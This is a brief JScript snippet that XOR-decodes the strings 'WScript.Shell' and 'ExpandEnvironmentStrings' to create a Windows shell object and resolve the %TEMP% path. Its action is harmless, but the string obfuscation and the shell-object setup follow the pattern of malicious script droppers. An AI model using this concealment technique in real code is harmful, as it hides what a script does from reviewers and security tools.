function unpack(bytes,key){var out="";for(var i=0;i<bytes.length;i++){out+=String.fromCharCode(bytes[i]^key.charCodeAt(i%key.length));}return out;}
var factory=ActiveXObject;var sh=new factory(unpack([54,49,0,19,11,19,21,76,48,9,7,15,13],"abc"));
sh[unpack([36,26,19,0,12,7,36,12,21,8,16,12,15,15,6,15,22,48,21,16,10,15,5,16],"abc")]("%TEMP%");
